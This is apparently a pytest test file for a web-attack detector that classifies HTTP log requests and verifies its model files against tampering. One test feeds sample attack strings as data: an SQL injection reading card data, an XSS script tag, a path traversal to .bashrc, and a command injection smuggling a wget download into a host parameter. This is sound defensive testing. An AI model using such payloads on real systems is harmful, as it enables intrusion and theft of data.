import json

import numpy as np
import pytest

from chainsentry import detector as module
from chainsentry.detector import Detector, ModelError
from chainsentry.evaluate import evaluate
from chainsentry.features import FeatureExtractor
from chainsentry.parser import parse_line
from chainsentry.traffic import _PAYLOADS, _PROBES, _SEARCHES, ATTACKS, TrafficGenerator


def classify(detector, *targets, status=200):
    events = [
        parse_line(
            f'192.0.2.{i} - - [10/Oct/2026:13:00:00 +0000] "GET {t} HTTP/1.1" {status} 5000 "-" '
            '"Mozilla/5.0 (X11; Linux x86_64; rv:143.0) Gecko/20100101 Firefox/143.0"'
        )
        for i, t in enumerate(targets)
    ]
    return detector.predict(FeatureExtractor().transform(events))


def test_quality_on_unseen_payloads(detector):
    report = evaluate(detector, seed=2024, sessions=800)
    assert report.recall > 0.97
    assert report.false_positive_rate < 0.005
    for name, family in report.families.items():
        assert family.attackers_caught == family.attackers, name


def test_no_payload_is_in_both_training_and_test():
    for lists in (*_PAYLOADS.values(), _PROBES, _SEARCHES):
        assert not set(lists["train"]) & set(lists["test"])


@pytest.mark.parametrize(
    ("target", "category"),
    [
        ("/item?id=4%27%20UNION%20SELECT%20card%20FROM%20orders--", "sqli"),
        ("/item?q=%3Cscript%3Efetch(1)%3C/script%3E", "xss"),
        ("/get?file=../../../../home/app/.bashrc", "path_traversal"),
        ("/dns?host=a.test;wget%20http://b.test/x", "command_injection"),
    ],
)
def test_names_the_attack_and_says_why(detector, target, category):
    (prediction,) = classify(detector, target)
    assert prediction.category == category
    assert prediction.reasons


def test_normal_requests_with_attack_like_words_pass(detector):
    predictions = classify(
        detector,
        "/search?q=O%27Reilly+books",
        "/search?q=select+a+gift+from+our+store",
        "/search?q=union+station",
        "/search?q=vector%3Cint%3E",
        "/blog/how-to-drop-a-table-in-a-restaurant",
    )
    assert [p.category for p in predictions] == ["benign"] * 5


def test_same_seed_gives_same_traffic_and_same_model():
    one, two = (TrafficGenerator(3).generate(20, 6) for _ in range(2))
    assert [s.event.raw for s in one] == [s.event.raw for s in two]
    rows = FeatureExtractor().transform([s.event for s in one])
    first, second = (Detector.train(seed=1, families=ATTACKS[:2]) for _ in range(2))
    assert first.predict(rows) == second.predict(rows)


def test_empty_input(detector):
    assert detector.predict(np.empty((0, 30))) == []


def test_save_and_load(detector, tmp_path, log_lines):
    fingerprint = detector.save(tmp_path)
    loaded = Detector.load(tmp_path)
    assert loaded.fingerprint == fingerprint
    rows = FeatureExtractor().transform([parse_line(line) for line in log_lines[:200]])
    assert loaded.predict(rows) == detector.predict(rows)


def test_changed_model_is_refused_before_it_can_run_code(detector, tmp_path, monkeypatch):
    detector.save(tmp_path)
    with (tmp_path / "model.joblib").open("ab") as handle:
        handle.write(b"x")

    def explode(*_):
        raise AssertionError("an altered model file must never be loaded")

    monkeypatch.setattr(module.joblib, "load", explode)
    with pytest.raises(ModelError, match="changed after training"):
        Detector.load(tmp_path)


def test_model_from_another_version_is_refused(detector, tmp_path):
    detector.save(tmp_path)
    manifest = json.loads((tmp_path / "model.json").read_text())
    (tmp_path / "model.json").write_text(json.dumps({**manifest, "scikit_learn": "0.1"}))
    with pytest.raises(ModelError, match="another version"):
        Detector.load(tmp_path)


@pytest.mark.parametrize("text", ["", "{}", "[]", "null"])
def test_damaged_manifest(detector, tmp_path, text):
    detector.save(tmp_path)
    (tmp_path / "model.json").write_text(text)
    with pytest.raises(ModelError, match="damaged"):
        Detector.load(tmp_path)


def test_missing_model(tmp_path):
    with pytest.raises(ModelError, match="chainsentry train"):
        Detector.load(tmp_path)
